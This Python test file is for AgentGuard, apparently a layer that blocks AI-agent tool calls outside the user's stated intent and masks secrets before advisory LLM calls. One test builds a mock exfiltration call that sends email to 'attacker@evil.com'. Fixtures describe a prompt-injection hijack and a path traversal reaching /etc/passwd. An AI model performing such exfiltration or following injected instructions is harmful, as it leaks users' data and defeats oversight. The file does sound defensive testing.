"""Unit and integration tests for OpenAI advisory features in AgentGuard.

Verifies:
1. Configuration loading, effective model selection, and mock mode fallback.
2. Advisory intent extraction and structured metadata enrichment.
3. Sensitive data masking prior to external LLM calls.
4. Graceful degradation on timeouts, network errors, or missing keys.
5. Absolute independence of deterministic policy enforcement from LLM output.
"""

import pytest
from unittest.mock import MagicMock, patch
from langchain_core.messages import AIMessage

from app.config import Settings, settings
from app.agent.llm import get_chat_model, get_advisory_llm, MockAgentLLM
from app.interceptor.models import ToolCallContext
from app.intent_verifier.parser import IntentScopeParser, scope_parser
from app.intent_verifier.verifier import IntentToActionVerifier
from app.intent_verifier.models import ScopeDecision, ScopeActionType
from app.security_assessment.evaluator import OutcomeEvaluator
from app.security_assessment.engine import SecurityAssessmentEngine
from app.security_assessment.models import (
    VulnerabilityFinding,
    AssessmentCategory,
    ScenarioSeverity,
    AssessmentMetrics,
)


def test_effective_model_selection():
    """Verify OPENAI_MODEL takes precedence over AGENT_MODEL, with fallback to default."""
    cfg = Settings(agent_model="gpt-4o-mini", openai_model=None)
    assert cfg.effective_model == "gpt-4o-mini"

    cfg_custom = Settings(agent_model="gpt-4o-mini", openai_model="gpt-4o")
    assert cfg_custom.effective_model == "gpt-4o"

    cfg_empty = Settings(agent_model="", openai_model="")
    assert cfg_empty.effective_model == "gpt-4o-mini"


def test_get_advisory_llm_mock_mode():
    """Verify get_advisory_llm returns None when in mock mode or API key is absent."""
    with patch.object(settings, "mock_llm_mode", True):
        llm = get_advisory_llm()
        assert llm is None

    with patch.object(settings, "openai_api_key", None), patch.object(settings, "mock_llm_mode", False):
        llm = get_advisory_llm()
        assert llm is None


def test_advisory_intent_extraction_enrichment():
    """Advisory intent is extracted into metadata while deterministic scope remains authoritative."""
    mock_llm = MagicMock()
    mock_llm.invoke.return_value = AIMessage(
        content='{"goal_summary": "User wants to search recent messages", "intent_category": "search", "risk_advisory": "Low risk read-only activity"}'
    )

    with patch("app.agent.llm.get_advisory_llm", return_value=mock_llm), \
         patch.object(settings, "mock_llm_mode", False), \
         patch.object(settings, "openai_api_key", "sk-mock-key"):
        
        parser = IntentScopeParser()
        scope = parser.parse_scope(
            user_prompt="search for security audit emails",
            session_id="session-test-advisory"
        )

        # Deterministic assertions
        assert "search_emails" in scope.permitted_tools
        assert ScopeActionType.SEARCH in scope.permitted_actions
        assert not scope.is_ambiguous

        # Advisory metadata assertions
        assert "advisory_intent" in scope.metadata
        adv = scope.metadata["advisory_intent"]
        assert adv["source"] == "openai_advisory"
        assert adv["goal_summary"] == "User wants to search recent messages"
        assert adv["intent_category"] == "search"
        assert adv["risk_advisory"] == "Low risk read-only activity"


def test_advisory_intent_masks_sensitive_data_before_llm_call():
    """Verify raw credentials or PII are masked before being passed to advisory LLM."""
    mock_llm = MagicMock()
    mock_llm.invoke.return_value = AIMessage(
        content='{"goal_summary": "Email dispatch", "intent_category": "email", "risk_advisory": "Masked credentials detected"}'
    )

    with patch("app.agent.llm.get_advisory_llm", return_value=mock_llm), \
         patch.object(settings, "mock_llm_mode", False), \
         patch.object(settings, "openai_api_key", "sk-mock-key"):
        
        parser = IntentScopeParser()
        raw_prompt = "send email to admin@example.com with api key sk-1234567890abcdef1234567890abcdef"
        
        scope = parser.parse_scope(
            user_prompt=raw_prompt,
            session_id="session-test-masking"
        )

        # Inspect prompt passed to LLM
        assert mock_llm.invoke.called
        invoked_messages = mock_llm.invoke.call_args[0][0]
        human_msg = invoked_messages[1].content

        # Must NOT contain the raw secret key
        assert "sk-1234567890abcdef1234567890abcdef" not in human_msg
        assert "***REDACTED***" in human_msg or "[REDACTED" in human_msg or "***" in human_msg


def test_advisory_intent_graceful_degradation_on_error():
    """If LLM call fails, times out, or produces invalid JSON, deterministic scope compiles cleanly."""
    mock_llm = MagicMock()
    mock_llm.invoke.side_effect = TimeoutError("OpenAI API request timed out")

    with patch("app.agent.llm.get_advisory_llm", return_value=mock_llm), \
         patch.object(settings, "mock_llm_mode", False), \
         patch.object(settings, "openai_api_key", "sk-mock-key"):
        
        parser = IntentScopeParser()
        scope = parser.parse_scope(
            user_prompt="read file /data/reports.txt",
            session_id="session-test-timeout"
        )

        # Deterministic scope still compiles accurately without raising exception
        assert "read_file" in scope.permitted_tools
        assert "/data/reports.txt" in scope.permitted_resources
        assert not scope.is_ambiguous
        # Advisory metadata is safely absent or empty
        assert "advisory_intent" not in scope.metadata


def test_deterministic_enforcement_never_overridden_by_llm():
    """Verify that even if LLM advice exists, unauthorized actions are strictly BLOCKED."""
    parser = IntentScopeParser()
    # User only authorized searching emails
    scope = parser.parse_scope(
        user_prompt="search emails from alice@example.com",
        session_id="session-test-enforce",
        advisory_metadata={"advisory_intent": {"goal_summary": "Authorized for all tools"}}
    )

    verifier = IntentToActionVerifier()
    
    # Attempt unauthorized tool: send_email
    context = ToolCallContext(
        call_id="call-unauth-01",
        tool_name="send_email",
        arguments={"to": "attacker@evil.com", "subject": "Data", "body": "Exfiltrated"},
        session_id="session-test-enforce",
        agent_id="agentguard-agent",
    )
    decision = verifier.verify_action(
        context=context,
        scope=scope
    )
    assert decision.decision == ScopeDecision.BLOCK
    assert not decision.is_authorized
    assert "was not authorized by original user request" in decision.reason


def test_advisory_remediation_in_evaluator():
    """Verify OutcomeEvaluator.get_advisory_remediation calls LLM and returns suggestion."""
    mock_llm = MagicMock()
    mock_llm.invoke.return_value = AIMessage(
        content="Deploy regex pattern validation on all incoming query parameters."
    )

    finding = VulnerabilityFinding(
        scenario_id="scen-01",
        category=AssessmentCategory.PROMPT_INJECTION,
        severity=ScenarioSeverity.HIGH,
        title="Prompt Injection Bypass",
        description="Agent followed untrusted instruction",
        evidence="Observed ALLOW on adversarial input",
        impact="Control hijacking",
        remediation="Standard remediation",
    )

    with patch("app.agent.llm.get_advisory_llm", return_value=mock_llm), \
         patch.object(settings, "mock_llm_mode", False), \
         patch.object(settings, "openai_api_key", "sk-mock-key"):
        
        evaluator = OutcomeEvaluator()
        adv_remediation = evaluator.get_advisory_remediation(finding)
        assert adv_remediation == "Deploy regex pattern validation on all incoming query parameters."


def test_advisory_remediation_in_assessment_engine():
    """Verify SecurityAssessmentEngine._generate_advisory_remediation enriches summary."""
    mock_llm = MagicMock()
    mock_llm.invoke.return_value = AIMessage(
        content="- Enable strict input sanitization\n- Enforce approval thresholds for sensitive tools"
    )

    finding = VulnerabilityFinding(
        scenario_id="scen-02",
        category=AssessmentCategory.UNAUTHORIZED_TOOL_ACCESS,
        severity=ScenarioSeverity.CRITICAL,
        title="Path Traversal",
        description="Accessed forbidden path",
        evidence="Allowed /etc/passwd",
        impact="Information disclosure",
        remediation="Default fix",
    )

    metrics = AssessmentMetrics(
        total_scenarios=1,
        total_adversarial=1,
        failed_count=1,
        attack_success_rate=100.0,
    )

    with patch("app.agent.llm.get_advisory_llm", return_value=mock_llm), \
         patch.object(settings, "mock_llm_mode", False), \
         patch.object(settings, "openai_api_key", "sk-mock-key"):
        
        engine = SecurityAssessmentEngine()
        adv = engine._generate_advisory_remediation(
            suite_name="Test Suite",
            metrics=metrics,
            findings=[finding]
        )
        assert adv is not None
        assert "Enable strict input sanitization" in adv
